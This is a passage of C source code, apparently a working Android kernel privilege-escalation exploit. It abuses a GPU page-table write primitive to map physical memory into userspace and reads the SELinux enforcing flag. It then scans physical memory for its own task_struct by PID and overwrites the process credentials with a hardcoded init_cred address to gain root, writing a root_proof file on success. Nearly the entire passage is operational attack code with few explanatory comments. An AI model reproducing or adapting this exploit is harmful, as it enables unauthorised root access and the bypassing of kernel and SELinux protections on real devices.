      unsigned long kva=0xffffffc001507200UL;
      unsigned long pa=(kva-0xffffffc000000000UL+0x40000000UL);
      uint32_t klo=((uint32_t)pa & 0xFFFFF000u) | (alo & 0xFFFu);
      uint32_t khi=ahi;
      printf("[K] selinux va=%lx pa=%lx pte_lo=%08x hi=%08x\n",kva,pa,klo,khi);
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
      SETTLE();
      gw32(gpage+(uint64_t)eb*8u, klo, 0x920);
      gw32(gpage+(uint64_t)eb*8u+4u, khi, 0x921);
      SETTLE();
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
      unsigned char *kp=(unsigned char*)(rb+(unsigned long)eb*0x1000+(kva&0xFFF));
      printf("[K] selinux_enforcing value=%u %s\n",*(volatile uint32_t*)kp,
             (*(volatile uint32_t*)kp==1u)?"KREAD-OK":"KREAD-NO");
      /* restore the page by re-running the GPU restore after the test */
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
      SETTLE();
      gw32(gpage+(uint64_t)eb*8u, blo, 0x922);
      gw32(gpage+(uint64_t)eb*8u+4u, bhi, 0x923);
      SETTLE();
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    }
    SETTLE();
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    uint32_t mr=guarded_rd((unsigned long)(rb+(unsigned long)eb*0x1000));
    printf("[5] restore-check=%08x magic_b=%08x %s\n",mr,mb,mr==mb?"RESTORED":"STILL-ARMED");
    /* ---- window self-check: map the window containing our own known magic
       page and verify the content through the bulk-filled PTEs ---- */
    { unsigned long aPA=alo&0xFFFFF000u;
      uint32_t B2=(uint32_t)(aPA&0xFFE00000u);
      uint32_t idx=(uint32_t)((aPA-B2)>>12);
      gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x6000u+((B2>>21)&0x7Fu));
      SETTLE();
      uint32_t got=*(volatile uint32_t*)(rb+(unsigned long)idx*0x1000);
      printf("[9] window-check B=%08x idx=%u expect=%08x got=%08x %s\n",
             B2,idx,ma,got,(got==ma)?"OK":"FAIL");
      gw_window(gpage,0,0,0,1,0x6800u+((B2>>21)&0x7Fu));
      SETTLE();
      if(got!=ma){ printf("[9] window mapping broken; parking\n");
                   park_forever("window mapping broken"); }
    }
    /* ---- physical task_struct finder + init_cred escalation ---- */
    static const uint64_t INIT_CRED = 0xffffffc0014e6490ULL;
    uint32_t startB=0x48800000u, endB=0x4cc00000u;
    { const char *e=getenv("START"); if(e) startB=(uint32_t)strtoul(e,0,0);
      e=getenv("END"); if(e) endB=(uint32_t)strtoul(e,0,0); }
    uint32_t mypid=getpid();
    uint32_t taskPA=0, winB=0; uint64_t credv=0;
    printf("[8] scan %08x-%08x pid=%u\n",startB,endB,mypid);
    for(uint32_t B=startB; B<endB && !taskPA; B+=0x200000u){
        printf("[8w] %08x\n",B); fflush(0);
        gw_window(gpage,B,alo&0xFFFu,ahi,0,0x4000u+((B>>21)&0x7Fu));
        /* force a TLB flush for the region: the scan reuses the same VAs for
           every window, so without this the CPU keeps stale translations */
        mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
        mprotect((void*)rb, RSTRIDE, PROT_READ);
        SETTLE();
        volatile unsigned char *w=(volatile unsigned char*)rb;
        int kv=0, cp=0;
        for(uint32_t o=0;o<0x200000u-0x1000u;o+=8u){
            uint64_t v=*(volatile uint64_t*)(w+o);
            if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
            kv++;
            uint64_t v2=*(volatile uint64_t*)(w+o+0xb8u);
            if(v2<0xffffffc000000000ULL||v2>=0xffffffc200000000ULL) continue;
            cp++;
            if(o<0xa00u) continue;
            uint32_t bo=o-0xa00u;
            if(bo+0xac0u>0x200000u) continue;
            if(*(volatile uint32_t*)(w+bo+0x3c8u)!=mypid) continue;
            taskPA=B+bo; winB=B; credv=v;
            printf("[8] TASK pa=%08x cred=%016llx pid=%u\n",
                   taskPA,(unsigned long long)v,mypid);
            break;
        }
        printf("[8k] %08x kv=%d cp=%d\n",B,kv,cp); fflush(0);
    }
    gw_window(gpage,0,0,0,1,0x4C00u); SETTLE();
    if(!taskPA){ printf("[8] task not found in range\n"); }
    else {
        mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
        volatile uint64_t *pr=(volatile uint64_t*)((volatile unsigned char*)rb+(taskPA-winB)+0xa00u);
        volatile uint64_t *pc=(volatile uint64_t*)((volatile unsigned char*)rb+(taskPA-winB)+0xab8u);
        printf("[8] before uid=%d cred=%016llx\n",getuid(),(unsigned long long)*pr);
        *pr=INIT_CRED; *pc=INIT_CRED;
        printf("[8] after uid=%d euid=%d\n",getuid(),geteuid());
        if(getuid()==0){
            int f=open("/data/local/tmp/root_proof",O_WRONLY|O_CREAT|O_TRUNC,0644);
            if(f>=0){ ssize_t z=write(f,"ROOT\n",5); (void)z; close(f); }
            printf("[8] ROOT achieved\n");
        }
        mprotect((void*)rb, RSTRIDE, PROT_READ);
        gw_window(gpage,0,0,0,1,0x5000u);
        SETTLE();
        printf("[8] disarmed\n");
    }
    park_forever("kernel read test done");
}
